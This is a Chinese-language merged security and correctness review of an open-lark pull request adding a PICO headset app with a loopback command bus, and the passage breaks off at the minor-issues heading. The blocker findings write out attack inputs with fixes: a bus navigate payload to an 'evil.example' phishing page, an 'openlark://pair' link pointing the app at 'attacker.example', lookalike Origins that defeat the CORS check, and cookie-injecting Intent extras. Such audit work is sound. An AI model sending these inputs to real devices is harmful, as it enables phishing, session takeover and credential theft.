# PR nwverse/open-lark#4304 四份独立评审合并报告（head `483a1ea5a73257102145d3a06dbc7e6183f85bb8`）

| 项 | 内容 |
|---|---|
| PR | nwverse/open-lark#4304《feat(spacepro): PICO 空间工作台、账号连接与头显会话》 |
| Head SHA | `483a1ea5a73257102145d3a06dbc7e6183f85bb8`（分支 `feat/pico-space-pro-spatial-client`，状态 OPEN，mergeable=MERGEABLE） |
| Base SHA | `704070045025722ad14081d15aae718fdf27505d`（main；本地 `origin/main` 与 merge-base 均为此值，即 CI `BASE_SHA`） |
| 规模 | 150 文件，+23,460 / −84：新 Android 应用 `android/spacepro/`（Kotlin/Compose，约 1.1 万行 + 10 个 JVM 套件 44 用例）、Web 空间模式 `src/client/features/spatial/`、`olk spatial` CLI 与 5 个 MCP 工具（`plugins/open-lark/`）、ADB 会话交接脚本 `scripts/spacepro-provision-local.sh` 与 `skills/openlark-spacepro/` |
| 合并整理日期 | 2026-12-04 |
| 评审来源 | correctness、uiux、security、intent 四份独立评审（同一 head） |

## 一句话结论

**需修改后合并：当前 head 有 5 个阻断项（总线导航绕过同源校验、回环总线无鉴权且浏览器防御可绕过、导出 Intent 对配对/配置无确认、生产包内置可达的假数据 Demo、总线连接异常可崩进程），且 head 的 Linux 质量门为红。** 阻断项修复并补齐测试、删除 Demo 面、CI 转绿（或挂上明确的主线基线修复与 waiver）后可进入复审；真机眼动/交互证据与免配对发现按本报告第 6、7 节排期验收。工程底座（AndroidKeyStore AES-GCM 凭据加密、PKCE 状态校验、provision 脚本密钥交接、Cookie 源隔离、会话修订守卫、44 个 Android JVM 测试、PR 新增 web/脚本测试）经四份评审与本次抽查确认可靠，**不需要重做**。

计数：阻断 5（B1–B5）；主要问题 8（M1–M8）；次要细节 33（S1–S33，已跨评审去重并按文件分组）；与用户要求差距 5 项（G1–G5）。

## 复核方法与标记约定

- 本次按任务要求抽查了顶部 5 类 Blocker/Major 主张（导航同源绕过、总线鉴权/CORS、导出 Intent、Demo 出厂、head CI 红），并追加复核了崩溃捕获、审批队列、WebView 设置、i18n、TS/MCP 细节、构建/CI 配置等约 30 个代码锚点。
- 复核方式：在 head 精确检出（工作树 clean，HEAD=`483a1ea`）直读源码；用 `git diff 7040700..HEAD` 核对 PR diff（`gh pr diff 4304` 因 diff 超过 GitHub 2 万行上限返回 HTTP 406 `too_large`，故以同一 head/base 的本地 diff 为准，文件数与增删行与 PR 元数据一致）；CI 用 `gh pr checks` 与 run `47179835531` 作业日志复核。
- 标记：**【已核实】**＝本次在 head 代码或 CI 日志中直接确认；**【待核实】**＝静态推断、需真机/渲染/动态复现，或仅由原评审给出、本次未重新验证。
- 四份评审独立复跑的结果作为旁证保留：Android `testDebugUnitTest` 44/44 通过（10 套件）、`lintDebug` 0 error/48 warning、debug APK 通过 apksigner v2 与 `zipalign -P 16`；head CI 中 PR 新增测试全部通过。
- 脱敏：非回环 IP、设备序列号、人名已脱敏（普通 LAN 地址示例写作 `<private-ip>`）；`127.0.0.1`/`::1` 是 PR 源码与公开文档中的协议回环常量，为保证修复可执行按原样保留；文件路径一律用仓库相对路径。

---

## 一、阻断项（合并前必须解决）

### B1. 总线/特效导航绕过同源校验，持有认证会话的 WebView 可被导向任意源 —— 【已核实】

**位置与事实链（均在 head 源码确认）：**

1. 外部深链路径已有正确守卫：`android/spacepro/app/src/main/kotlin/com/nwverse/openlark/spacepro/state/SpatialWorkspaceStore.kt:293-302`（`handleOpenDeepLink`）对绝对 `http(s)` 目标比较 `ConnectionConfigParser.originOf(target)` 与 `originOf(_state.value.hostUrl)`，不一致直接 `return false`；并有测试 `SpatialWorkspaceStoreTest.kt` 的 `openDeepLinkNavigatesOrDetachesAndBlocksForeignOrigins` 锁定。
2. 总线命令路径没有等价检查：同文件 `:1181-1187`，`SpatialEffectCommand.Navigate` 直接调用 `navigateWebPath(command.routePath)` 或 `tearOffCurrentWindow(customUrl = command.routePath)`；`activateSpotlight` 在 `:1200-1202` 对 `effect.targetUrl` 立即导航（无捏合手势）；overlay 按钮回调 `ui/OpenLarkMainWorkspace.kt:270-271` 为 `onNavigateRoute = { routeOrUrl -> store.navigateWebPath(routeOrUrl) }`，覆盖 briefing CTA、toast Open、spotlight Focus 等入口。
3. URL 解析对绝对地址原样放行：`network/ConnectionConfigParser.kt:79-100`（`buildSpatialWebUrl`）中绝对 `http(s)` 的 `pathOrUrl` 直接作为 `resolved`，随后 `:97` 取 `targetOrigin = originOf(resolved) ?: origin`、`:100` 用该源拼最终 URL，只追加 `spatial=1` 与 `ol_account` 参数，不做同源比较。
4. 加载 sink 无二次校验：`ui/OpenLarkWebEngine.kt:175-178` 跨源导航直接 `wv.loadUrl(targetUrl)`；`:391-409` 的 `shouldOverrideUrlLoading` 对所有 http/https 返回 false（在 WebView 内加载）。

**后果：** 能访问 `127.0.0.1:3399` 的调用方（见 B2：任意本机 App、Mac 本地进程、或经浏览器 CSRF/WS 的网页）发送 `{"type":"spatial.navigate","payload":{"routePath":"https://evil.example/phish"}}`，主 WebView（持有 Owner CookieManager 会话、原生 JS bridge、无地址栏的原生壳）即加载钓鱼页；攻击者可仿冒登录截获 Owner/飞书凭据。钓鱼页还可发起 `openlark://pair?...`，经 `OpenLarkWebEngine.kt:397-400` 进入 `applyPairingPayload` 无确认重配主机（B3）；注入脚本/样式的门控比较的是当前 `state.hostUrl`（`OpenLarkWebEngine.kt:420-433`），主机被改到攻击者源后注入对该源重新生效，形成钓鱼→配置接管链。Cookie 本身按域隔离、bridge 仅两个位置上报方法，因此主要风险是受信壳内钓鱼/UI 欺骗与脚本上下文暴露，而非直接读 Cookie。

**修复要点：** 把可信 URL 解析收敛到一处（建议在 `navigateWebPath`/`tearOffCurrentWindow` 内部统一校验，使总线、overlay、快捷命令全部覆盖）：相对路径归一为 `/...`；绝对 `http(s)` 仅当 `originOf(url) == originOf(state.hostUrl)` 放行，否则拒绝命令并向总线返回 400/`ok:false`（若对应审批关联则 `resolveApproval(id, false)`），或改由系统浏览器 `ACTION_VIEW` 打开外域。在命令入队/解析层校验 `routePath`/`targetUrl`/`routeUrl`/`actionUrl`。补 Kotlin 测试：`SpatialEffectCommand.Navigate` 与 briefing/toast/spotlight 动作 URL 的外域拒绝，镜像现有深链测试。

### B2. 回环 Effects Bus 无调用方鉴权，CORS 前缀、简单请求 CSRF、WebSocket Origin 三道浏览器防御均可绕过 —— 【已核实】

**位置与事实：**

- 服务端 `agent/SpatialEffectsBusServer.kt:133-152` 绑定 `127.0.0.1:3399`（回环绑定本身正确），但构造参数（`:110-117`）与所有路由均无 token/调用方校验；`POST /command|/effects|/rpc`（`:304-345`）直接解析执行；`/ws`、`/events` 升级（`:248-258`、`:433-468`）不校验 Origin，握手后立即推送 `/state` 快照（`:453`），任意文本帧可派发命令。
- 总线随应用无条件自启：`platform/OpenLarkSpatialApplication.kt:13` → `SpatialWorkspaceStore.init`（`state/SpatialWorkspaceStore.kt:187-217`），`startEffectsBusAutomatically = true`（`:137`、`:209-211`）；没有用户开关，`shutdown()` 无调用方。
- CORS 前缀匹配错误：`appendLoopbackCors`（`SpatialEffectsBusServer.kt:541-547`）用 `origin.startsWith("http://127.0.0.1") || origin.startsWith("http://localhost")`，并把该 Origin 原样写入 `Access-Control-Allow-Origin`（响应 `:502-526`、预检 `:243-246`/`:528-539`）。`http://127.0.0.1.attacker.example`、`http://localhost.evil.com`、`http://localhostevil.com` 均命中（攻击者可用通配 DNS 控制此类域名），此类页面可读取 `/state`（当前 WebView URL、账号槽、在途审批 ID，快照字段见 `:485-495`）与所有命令响应。
- 简单请求 CSRF：请求体在 `:260-264` 读取后不检查 Content-Type 即交给解析器；跨域 `POST /command` 用 `Content-Type: text/plain` + JSON 体属于 CORS 简单请求，不触发预检，命令（B1 导航、卡片/审批注入）照常执行；`navigator.sendBeacon` 同样可行。
- Android 回环不做 UID 隔离：任何持有普通 `INTERNET` 权限（安装时自动授予）的已装 App 都能向 `127.0.0.1:3399` 发原始套接字。Mac 侧 `scripts/spacepro-provision-local.sh` 建立 `adb forward tcp:13399 tcp:3399`，隧道存活期间本机任何进程与浏览器页面都能经 `127.0.0.1:13399` 到达同一无鉴权控制面。
- TS 客户端 `plugins/open-lark/src/spatial-effects.ts:120-145` 对 busUrl 做严格回环主机白名单，只保护 Mac→设备方向；设备端服务没有对等校验。文档 `docs/pico-space-pro.md` 以"严格回环隔离"作为安全基线，不能覆盖同设备 App 与 Web 内容。

**后果：** 恶意头显 App 可直接 POST `spatial.briefing`/`spatial.approval_gate` 注入原生样式卡片与物理同意卡（标题/预览完全攻击者可控）、读取状态、触发 B1；用户在 PICO 浏览器或 App WebView 中打开恶意网页时，可被 fire-and-forget 驱动整条链。

**修复要点（分层）：**

1. 每安装随机 bus token，存入 AndroidKeyStore 支撑的 `SecureOpenLarkStore`（或 MODE_PRIVATE 随机值加密）；HTTP 变更路由要求 `Authorization: Bearer <token>`，WS 握手要求 `?token=` 或 `Sec-WebSocket-Protocol`；缺失/错误返回 401/握手 403 并关闭。
2. `scripts/spacepro-provision-local.sh` 经现有 `run-as` 私有缓存通道读取/交接 token（与 cookie 同一套 `umask 077` staged 文件模式），导出 `OPEN_LARK_SPACEPRO_TOKEN`；`SpatialEffectsClient`、`olk spatial`、MCP `busUrl` schema 与技能文档同步携带。
3. CORS/Origin 改为 `java.net.URI` 精确解析：host 为 `127.0.0.1`/`localhost`/`::1`（端口不限，WebView 源是 `:3333`、总线是 `:3399`）才反射；WS 握手同规则，不符 403。
4. `/command` 等要求 `Content-Type: application/json`，使浏览器 JSON 调用进入预检并受白名单约束；对带 `Origin` 的请求统一校验。
5. `/state` 与 WS 快照要求 token；未鉴权 `/health` 只给计数，不返回 `currentWebUrl`/账号槽/ID。
6. 在"账号与连接"提供总线开关（默认随 provisioned 流程开启），并在文档改写威胁模型：回环只是网络边界，调用方认证才是安全边界。补 401/403 与 lookalike Origin（`http://localhost.evil.com`）回归测试。

### B3. 导出的 LaunchActivity 对 `openlark://pair` 与本地 provision 意图无确认，且保留直传 Cookie 的 Intent extra 通道 —— 【已核实】

**位置与事实：**

- `android/spacepro/app/src/main/AndroidManifest.xml:34` `.platform.LaunchActivity` 为 `android:exported="true"` 且无 `android:permission`；`:50-57` 的 VIEW filter 声明 `openlark` 的 `auth`/`pair`/`open` 三个 host，`:59-64` 另有一个只有 `android:scheme="openlark"` 的 catch-all filter（含 `BROWSABLE`），扩大了任意 `openlark://<host>` 的入口面。
- `platform/LaunchActivity.kt:81-95`（`handleIncomingIntent`）把任意 `openlark://` data 与 `ACTION_PROVISION_LOCAL` 直接交给 `SpatialWorkspaceStore.handleIncomingIntent`；`onCreate`/`onNewIntent` 均走此路径。
- `state/SpatialWorkspaceStore.kt:272-274` 用 `uriString.startsWith("openlark://pair")` 前缀匹配（也匹配 `openlark://pairxyz`），直接调用 `applyPairingPayload`（`:571-605`）：静默保存新 `hostUrl`、`agentBaseUrl`、`agentToken`（仅非空时保存，见 M 类凭据清理问题）、`holoVoiceWsUrl`，随后 `refreshSession(reloadWebOnAuthenticated = true)`；全程无确认 UI。配对解析接受任意 https 主机与任意 `ws/wss` captions 地址（`network/ConnectionConfigParser.kt:103-126,175-223`）。
- `handleLocalProvisioningIntent`（`SpatialWorkspaceStore.kt:366-477`）只校验 `extra_host_url` 为 loopback（`:372-383`）；任意已装 App 可显式发 Intent 带 `extra_host_url=http://127.0.0.1:<攻击者端口>`（攻击者可在回环绑端口），并通过 `EXTRA_OWNER_COOKIE` 字符串 extra 直接注入 Cookie（`:393-396`、`:408-430`），应用安装 Cookie、切换主机并 reload 认证态。脚本本身正确使用 `run-as` 私有 staged 文件（`:388-392`、`:479-493`），但 binder extra 是另一条更弱的开放通道；`EXTRA_DEBUG_TOKEN` 同理（`:398-402,433-466`）。
- WebView 内任意页面可触发同一处理：`OpenLarkWebEngine.kt:397-400` 把每个 `openlark:` URI 路由到 `store.handleIncomingIntent`，不要求用户手势。

**后果：** 任意 App 可显式 Intent 重配主机/替换会话（配置注入与会话覆盖；不能读取现有 Cookie）；任意网页/App 可发 `openlark://pair?url=https://attacker.example&token=...&captions=wss://...`，经系统 scheme 入口或 WebView 内自动路由后，App 连到攻击者服务器；攻击者返回 `authenticated:true` 与身份后，App 进入已认证壳，用户在 `OpenLarkAuthSheet` 输入的 Owner 密码/TOTP（`OpenLarkAuthSheet.kt` → `loginWithOwnerPassword` 发往 `state.hostUrl`）发往攻击者。origin 变更会清旧 Owner Cookie（`network/OpenLarkCookieBridge.kt`），故旧会话不泄露给新源，但会话被覆盖且形成可信壳钓鱼。

**修复要点：**

1. 任何主机/配对/provision 变更先弹原生确认 sheet，明确展示新 origin（scheme+host+port）与将写入的配置项，用户显式点确认后才执行 `applyPairingPayload`/`handleLocalProvisioningIntent`；WebView 内非用户手势触发的 `openlark://pair` 一律先入待确认队列。
2. Manifest 删除 catch-all filter，只保留 `auth`/`pair`/`open`；代码把 pair 匹配改为 `uri.host == "pair"` 精确判断。
3. `ACTION_PROVISION_LOCAL` 加一次性 nonce：脚本生成随机 nonce 写入 staged 缓存文件，Intent extra 携带同值，App 比对一致才接受；或改用 signature 级自定义权限/仅允许 ADB shell UID 调用。删除 `EXTRA_OWNER_COOKIE`/`EXTRA_DEBUG_TOKEN` 直接 extra 路径，密钥只允许经 app-private staged 文件进入。
4. 限制配对/captions 地址：captions WS 仅允许 loopback 或与配置主机同源；https 配对主机同样走确认。
5. 补 Intent 注入与确认流的 JVM/仪器测试。

### B4. 完整假数据 Demo 模式随生产包发布，路由位于登录门之前且有生产入口 —— 【已核实】

**位置与事实：**

- 三个新文件均在本 PR diff 内：`src/client/features/spatial/spatial-demo-data.ts`（约 414 行虚构工作区：虚构工作室名、虚构人物、假对话/文档/日历/邮件/字幕数据）、`src/client/features/spatial/spatial-demo-page.tsx`（约 1101 行可交互假应用）、`src/client/pages/spatial-demo.tsx`。
- `src/client/app.tsx:287-306`：`SpatialDemoPage` 是生产 `App` 的 lazy 分支；`isSpatialDemoLocation`（`src/client/features/spatial/spatial-signal.ts:24-36`，匹配 `/spatial-demo` 路径、`?spatial-demo=1` 或 `?spatial=1&demo=1`）为真时，在 `<OwnerAuthGate />`（`app.tsx:306`）之前直接渲染 Demo，无需登录、无需服务器。
- 真实空间 HUD 内有字面 **Demo** 按钮：`src/client/features/spatial/spatial-workspace-hud.tsx:158-165`，`onNavigate("/spatial-demo?spatial=1")`；HUD 挂载于真实 `WorkspaceShell`（`src/client/app.tsx:1429` 一带）。
- 三份 manifest 均含 `"Offline Spatial Demo"` 快捷方式指向 `/spatial-demo?spatial=1`：`public/app.webmanifest:88-96`、`src/client/public/app.webmanifest:88-96`、`plugins/open-lark/server/app.webmanifest:88-96`（三副本内容一致）。
- `src/client/index.html:253-255` 的内联 `window.routes` 注册了 `/spatial-demo`。
- 已核缓解细节：APK 壳内 CSS `html[data-spacepro-shell="1"] .spatial-live-ornament { display:none !important; }`（`src/client/styles/spatial-mode.css:203-210`）隐藏了 APK WebView 里的 HUD Demo 按钮；但 `/spatial-demo` 页面本身不被隐藏，零 APK 的 PICO 浏览器/WebApp 路径不打 `data-spacepro-shell` 标记，且 B1 的 `spatial.navigate` 可把 APK 内 WebView 导向该路径。PR 描述未披露该路由，只把 `?spatial=1` 描述为样式预览。

**后果：** 安装本 PR 客户端或打开 PICO manifest 快捷方式的用户会进入一个 polished、可交互但全是虚构数据的"工作区"，与项目"生产级、真实数据、无 mock/demo"的验收方向（本仓 `docs/handoff/MASTER_BACKLOG.md` T06 要求真实 Owner 会话跑 5 条只读链路）直接冲突，也损害产品可信度；Demo chunk 经 lazy import 仍进入生产构建产物。

**修复要点（合并前）：** 删除 `spatial-demo-page.tsx`、`spatial-demo-data.ts`、`pages/spatial-demo.tsx`、`app.tsx` 的 lazy import 与提前返回分支、`index.html` 路由条目、HUD 的 Demo 按钮、三份 manifest 的 Demo shortcut 及只服务 Demo 的测试。若确需样式展示页，移到独立分支/仓库，或用 `VITE_SPATIAL_DEMO` 类构建开关隔离（生产构建不产出该 chunk、manifest 不引用）。

### B5. Bus 连接协程只捕获 IOException，命令分发中的运行时异常可崩溃进程并取消 accept 循环 —— 【已核实（代码结构）；崩溃触发未做动态复现】

**位置与事实：**

- `SpatialEffectsBusServer.kt:213-272`（`handleConnection`）整体 `try { ... } catch (_: IOException) { } finally { ... }`（`:265-271`）；WebSocket 循环 `:455-482` 同样只 `catch (_: IOException)`（`:477`）。
- 每个连接在 accept 协程内以 `launch(ioDispatcher) { handleConnection(client) }` 启动（`:143-150`），该连接协程是 acceptJob 的子协程；Store 作用域为 `CoroutineScope(SupervisorJob() + Dispatchers.Main.immediate)` 且未安装 `CoroutineExceptionHandler`（`SpatialWorkspaceStore.kt:138`）。非 IO 的 `RuntimeException` 逃逸后会取消 acceptJob，并沿作用域到达 Android 默认未捕获异常处理器终止进程；`:3399` 总线随进程死亡，直到重启。
- 解析器对畸形 JSON 有 `isFailure` 路径，但 `dispatchCommand` → `onCommand`（`::handleSpatialEffectCommand`）进入约 1500 行 Store 逻辑，触及 StateFlow、CookieManager、Compose 状态持有者、音频与窗口状态；vendor WebView/Audio 行为或未来字段都可能抛出非 IO 异常。现有 `SpatialEffectsBusServerTest` 只覆盖 happy path（且用自带 SupervisorJob 作用域），无故障注入。

**后果：** 本地恶意调用方（B2 无鉴权）可探测/投喂能触发分发异常的命令，使 App 崩溃、总线长时间不可用，影响所有 agent 工作流；属于可被本地攻击者利用的可用性问题。

**修复要点：** 每连接处理包 `runCatching { ... }` 捕获 `Throwable`（记录脱敏异常信息，HTTP 回 400、WS 关闭连接）；每个连接用独立 supervisor 作用域启动，保证单连接异常不取消 accept 循环；Store scope 增加 `CoroutineExceptionHandler` 记录而非崩溃；新增 JVM 测试投喂畸形 JSON、超大/异常字段、分发桩抛异常等输入，断言服务器继续接受新连接。

---

## 二、主要问题

### M1. Head 的 Linux 质量门为红，PR 验证叙述停在旧提交 —— 【已核实】

- `gh pr checks 4304`：`Linux quality gates` = fail（run `47179835531` / job `144515960827`，run headSha 经 API 确认为 `483a1ea`）；`Style guards` = pass。
- 作业日志复核：Node 单测 **7 个测试文件 / 20 个用例失败**（`i18n-active-features` 14 个语言键、`i18n-bundles`、`i18n-hi-in-complete`、`chunk-reload-composer`、`document-no-access`、`front-proxy-sign-in`、`request-hook-chain`；汇总行 `Test Files 7 failed | 3204 passed`）；浏览器测试 **1 文件 / 2 用例失败**（`test/client/docx-sheet-inline-browser.test.ts`，汇总 `1 failed | 310 passed`）。
- 失败集合与 base `7040700` 的主线漂移一致（#4299/#4303 合入带来的 `desktopApp.webLinks*`、`settings.trainer.standInDialog.concurrency*` 等 i18n 键与 HK 包预算），PR 未触碰这些文件；PR 新增测试（`spatial-mode`、`spatial-boot`、`spatial-workspace-search`、`spatial-effects`、`b5-pwa-share`、`spacepro-provision-local`、`olk-cli` 等）在日志中均通过。
- PR 描述的 CI 表引用旧 run `47155712746`@`46029f3`，计数（"21 项"、23 行表、head 实际 20+2）互相不一致；"Measure the base branch's bundle" 步骤 exit 128（self-hosted runner 上 `bundle-base` worktree 已注册），base-vs-PR 包对比未执行；绝对预算门通过，CSS 预算偏紧（约 576.7 / 588.8 kB）。
- 处理建议：按本仓 `docs/handoff/MASTER_BACKLOG.md` T07 先在 main 独立修复基线（补缺失 i18n 键/调整 HK 预算、排查两个 docx-sheet 浏览器用例），再 rebase 本 PR 重跑取得 head 绿；若合并策略允许带红，必须在 PR 描述挂基线修复跟踪项与 waiver，并把验证章节更新到 `483a1ea` 的真实 run 与计数。

### M2. 零 APK 的 WebSpatial/PICO 浏览器路径全英文硬编码，违反中文默认要求 —— 【已核实】

- `src/client/features/spatial/` 下所有 `.tsx` 均无 `useTranslation`/i18n 引用（本次 grep 为空）。硬编码英文包括：HUD 目的地（Inbox/Docs/Calendar/Mail/Focus）、`Focus On/All`、`Detach Panel`、`Reuse Panel (N×)`、`Demo`、`2D Mode`（`spatial-workspace-hud.tsx:40-46,132-174`）；语音组件 `spatial-voice-composer.tsx` 的 `Listening · Voice-to-Reply`、`Send Voice`、`Stop Dictation`、`Voice Reply`、英文占位符与模拟台词；`spatial-echo-guard-pill.tsx` 的 `USB-C Headphones`、`PICO Open-Ear Speakers`、`Mic Muted · Echo-Safe`、`Echo Risk · Loopback Guard Off`、`AEC On` 等。
- 三份 `app.webmanifest` 的 `name`/`short_name`/`description`/shortcut 均为英文（如 `Open Lark Spatial`、`Open Lark XR`），无 `name_zh-CN`。
- 原生 APK 默认 `res/values/strings.xml` 即为简体中文且 `values-en` 完整（已核），APK 壳内这些 web 装饰被 shell CSS 隐藏；但 `docs/pico-space-pro.md` §4 把 PICO 浏览器/WebApp（PICO UA 或 `?spatial=1` 自动激活）列为受支持零 APK 路径，文档并称其"沿用 OpenLark Web i18n"，而 web i18n 对未识别 locale 回退 en-US。默认 zh-CN 用户在该路径看到全英文控制条，与原生壳及产品中文默认矛盾。
- 修复：新增 `spatial.*` 命名空间资源并入现有 react-i18next bundle，zh-CN 默认 + en；manifest 名称/快捷方式按 locale 生成或提供 PICO 支持的中文变体；英文模拟语音台词改中文或在生产移除模拟路径。

### M3. 物理审批门的 ID 语义、队列/记录无界、过期不执行、关停空 ID —— 【已核实】

- **ID 可覆盖在途门：** `SpatialEffectsBusServer.kt:398-404` 对每个 ApprovalGate 执行 `approvalRecords[id] = Pending` 与 `approvalWaiters[id] = CompletableDeferred()`，不检查是否已存在；调用方从无鉴权 `/state`（B2）获知或猜测在途 ID 后重发同 ID，可替换卡片内容并使原长轮询等待者成为孤儿（map 已指向新 waiter），佩戴者确认时解析到攻击者等待，合法 agent 超时 fail-closed。
- **无界增长：** `SpatialWorkspaceStore.kt:1221-1226` `enqueueApprovalGate` 仅按 id 去重后追加，无容量上限（briefing 有 `MAX_BRIEFINGS = 6`，审批没有）；Bus 的 `approvalRecords`/`approvalWaiters`（`:122-123`）只插入不淘汰，终态记录保留整个进程生命周期；`SpatialEffectsParser` 对 title/payloadPreview/actionLabel 无字段长度上限（仅有 256 KB body 上限）。
- **过期不执行：** `expiresAtMs` 在 `agent/SpatialEffectsParser.kt` 被解析，但 `ui/SpatialEffectsOverlay.kt` 中 `LaunchedEffect` 只覆盖 spotlight（`:105-112`）与 toast（`:114-121`），审批 modal（约 `:621-784`）无过期定时器；卡片可无限停留，而 CLI/MCP 等待端超时上限 300 s，迟到的 Confirm 仍会 resolve 已超时的门。
- **关停语义错误：** `SpatialEffectsBusServer.kt:161-171` `stop()` 用 `ApprovalDecisionRecord(id = "", status = Expired)` 完成所有等待者，按 gate id 关联的客户端无法匹配。
- 修复：服务端为审批门生成随机 ID（忽略客户端 ID，或按调用方 nonce 命名空间）；重复 pending ID 拒绝而非覆盖；审批队列设上限（如最新 4–6 条，驱逐时调 `resolveApproval(id, false)` 让等待者收到 dismissed）；终态记录按 TTL/容量淘汰；modal 加 `LaunchedEffect(approval.id, expiresAtMs)` 到期走 store 过期路径并以 `Expired` resolve；`stop()` 用每个 waiter 自己的 gateId 完成。

### M4. 承载认证会话的 WebView 安全设置宽于必要，放大 B1/B3 —— 【已核实】

`ui/OpenLarkWebEngine.kt`：`:292` `setAcceptThirdPartyCookies(this, true)`；`:298` `allowFileAccess = true`（`:299` `allowContentAccess = true` 是文件选择器 content URI 所需，可保留）；`:301` `MIXED_CONTENT_COMPATIBILITY_MODE`；`:307-308` `setSupportMultipleWindows(true)` + `javaScriptCanOpenWindowsAutomatically = true`；`onCreateWindow`（`:361-387`）对非 `openlark://` 的 `extraUrl` 直接 `view.loadUrl(...)`（`:383`），仅同源 tear-off 有 origin 门（`:377-382`）。

已确认的正确项（修复时保留）：`onPermissionRequest` 仅对精确 hostOrigin 授权麦克风等（`:351-359`）；注入 CSS/JS 与 bridge 按源门控（`:420-433`）；JS bridge 只有 `onLocationChanged`/`onTextSharePresented` 两个良性方法（`:313-335`）；文件选择器每次异步步骤重验信任与同 UID 提供者（`ui/SpatialFilePicker.kt`）。

修复：`allowFileAccess = false`；第三方 Cookie 关闭；混合内容改 `MIXED_CONTENT_NEVER_ALLOW`（支持的服务器为回环 http 或 https）；`onCreateWindow` 中跨源 http(s) 交 `Intent.ACTION_VIEW` 系统浏览器、同源才在视图内处理；改后回归系统文件选择/附件流程。

### M5. WebSpatial Echo-Guard 控件是不接音频链的假开关，风险色浅色可读性存疑 —— 功能部分【已核实】；对比度【待核实（需渲染）】

- `src/client/features/spatial/spatial-workspace-hud.tsx:67-69` 的 `micMuted`/`echoGuardActive`/`outputIndex` 都是组件内 `useState`；`:185-198` 的回调只翻转状态或在三个硬编码输出名间循环；`spatial-echo-guard-pill.tsx` 的 `evaluateEchoGuardState` 是纯展示函数，不接触 `getUserMedia` 轨道、WebAudio 或任何路由 API。用户点"Echo-Guard AEC On"只改徽章，音频链无任何变化，对会议场景是虚假安全反馈。
- 配色级联需渲染确认：`src/client/features/spatial/spatial-mode.css:23-24` 定义深色粉彩 `--spatial-risk: #fda4af`、`--spatial-risk-bg: rgb(244 63 94 / 22%)`；同文件 `:218-219` 另有浅色 risk token（`#be123c`/`#ffe4e6`）；而 `src/client/styles/spatial-mode.css:26-37` 的白色覆盖块重映射了 text/glass/accent 但未重映射 risk/safe/meeting。WebSpatial 路径两套样式同时加载，最终取哪个 token 取决于选择器与顺序；原评审像素估算浅粉风险字在近白玻璃上对比约 1.6:1。
- 修复：要么把 pill 接到真实麦克风轨道静音/AEC 状态与输出路由，要么在纯 web 路径渲染为静态状态并注明"请使用原生客户端获得回声防护"、禁用开关；补齐浅色 risk/safe token（可对齐 Compose `ui/SpatialPalette.kt:47-50` 的 `#A52E35`/`#FAE8EA`、`#24664A`/`#E6F2EB`）并做截图对比度验收。

### M6. 底部语音/字幕 Ribbon 与 PICO Toolbar 同边且无 inset 协调，存在遮挡与目标冲突风险 —— 【待核实（需真机）】

`ui/OpenLarkMainWorkspace.kt:238-265` 的语音胶囊 Ribbon 为 `Alignment.BottomCenter`、`padding(bottom = 20.dp, start/end = 24.dp)`，其中含 60dp"停止"按钮（`LiveVoiceCaptureCapsule`，`:604-645`）；`BottomSpatialToolbarOrnament`（`:411-427`、`:447-583`）有 4–5 个 `ActionButtonHeight = 60.dp` 按钮加 PICO Toolbar 材质内边距，约占底部 80–100dp；注入的 `spatial-mode.css` 未给 web composer 预留底部安全区。听写/字幕出现时 Ribbon 与 Toolbar 语音态同时锚定底部中央，WebView 内聊天输入框也在页面底部。PICO `Toolbar`/`TabBar` 由 SDK 空间层渲染（`:339` 注释），静态代码不能定论实际占位；PR 自述眼内 Dock 实拍与本版冷启动/交互待佩戴验证，且最后两个 head 提交（`163909042`、`483a1ea5`）晚于仅有的设备截图证据。

修复：定义共享底部 inset token（约 96–110dp = Toolbar + 间距），Ribbon 上移到该 inset；shell 模式 CSS 给 `.workspace-shell`/聊天 composer 加对应 `padding-bottom`/`margin-bottom`；在修复后 head 上用眼动+捏合验收语音/字幕/通知三种 Ribbon 状态与 Toolbar、web 输入框的重叠。

### M7. 物理审批门是独立 UX 原语，未强制接入真实 Lark 写路径 —— 【已核实】

五个 spatial MCP 工具注册于 `plugins/open-lark/src/main.ts:2387-2531`，共用 `SPATIAL_EFFECT_ANNOTATIONS`（`:2370-2376`）；真实写工具只受 `mcpConfig.readOnly`/toolsets 控制（`main.ts:976` 一带）；`olk` 写/回复命令不调用总线，审批门只被专用命令 `plugins/open-lark/src/olk/spatial-command.ts:333`（`olk spatial approval_gate`）调用；本次 grep `plugins/open-lark/src/olk` 与 `src/server` 未发现 write/reply 路径调用 gate。同意要求目前是 `docs/pico-space-pro.md:335` 与 `skills/openlark-spacepro/SKILL.md:24` 的约定文字。

后果：不遵守技能约定的 MCP/CLI 客户端可直接发送消息，佩戴者物理确认不是强制门禁；PR 的安全叙述（"AI 执行发送前应先发起 approval_gate"）与实际强制力不符。

修复（二选一或组合）：MCP write/reply 与 `olk` 发送在总线可达时默认走 `approval_gate --wait`，非 `approved` 即中止，提供显式 opt-out 配置；或在文档/技能/PR 描述中明确该门是 SDK/UX 原语，同意强制责任在 agent runtime。建议前者作为产品化目标。

### M8. 首次使用在头显内是死路：无脚本/隧道/会话交接引导，配对链接无 App 内生产者 —— 【已核实】

- 默认主机 `model/SpatialModels.kt:118` `DEFAULT_OWNER_BASE_URL = "http://127.0.0.1:3333"`；该地址只有在 Mac 上运行 `scripts/spacepro-provision-local.sh`（建 `adb reverse` 并 staged Owner 会话）或手动配好隧道后才可达。
- App 内 Kotlin/资源中没有任何对 provision 脚本、ADB、`docs/pico-space-pro.md` 的引用（grep 仅见占位 `https://openlark.example`）；离线卡提示 `res/values/strings.xml:123-129` 仅"请确认电脑上的 OpenLark 正在运行，且头显与电脑已连接"，不区分 USB/Wi-Fi/ADB reverse/服务未启动/地址错误。
- `openlark://pair` 没有任何 App 内生成入口：Manifest 无 `CAMERA` 权限（本次 grep 计数 0），无扫码器；唯一真实配对路径是面向 agent/CLI 的脚本 + 技能。PR 描述"第一次使用可在登录页选择连接设置完成认证"省略了服务器/隧道/会话前置条件。

修复：HostConfig 标签页与离线卡内加编号首跑指南（电脑运行脚本或让助手运行 `openlark-spacepro` 技能 → 保持 USB/同网 → 回 App 保存验证）、文档链接/二维码；错误文案区分隧道缺失、服务未运行、地址错误、明文被拦；由 Mac 端脚本生成可扫的配对 QR（与 G3 一并设计）。

---

## 三、次要问题与细节（合并去重，按文件分组）

### `android/spacepro/.../state/SpatialWorkspaceStore.kt`、`network/SecureOpenLarkStore.kt`

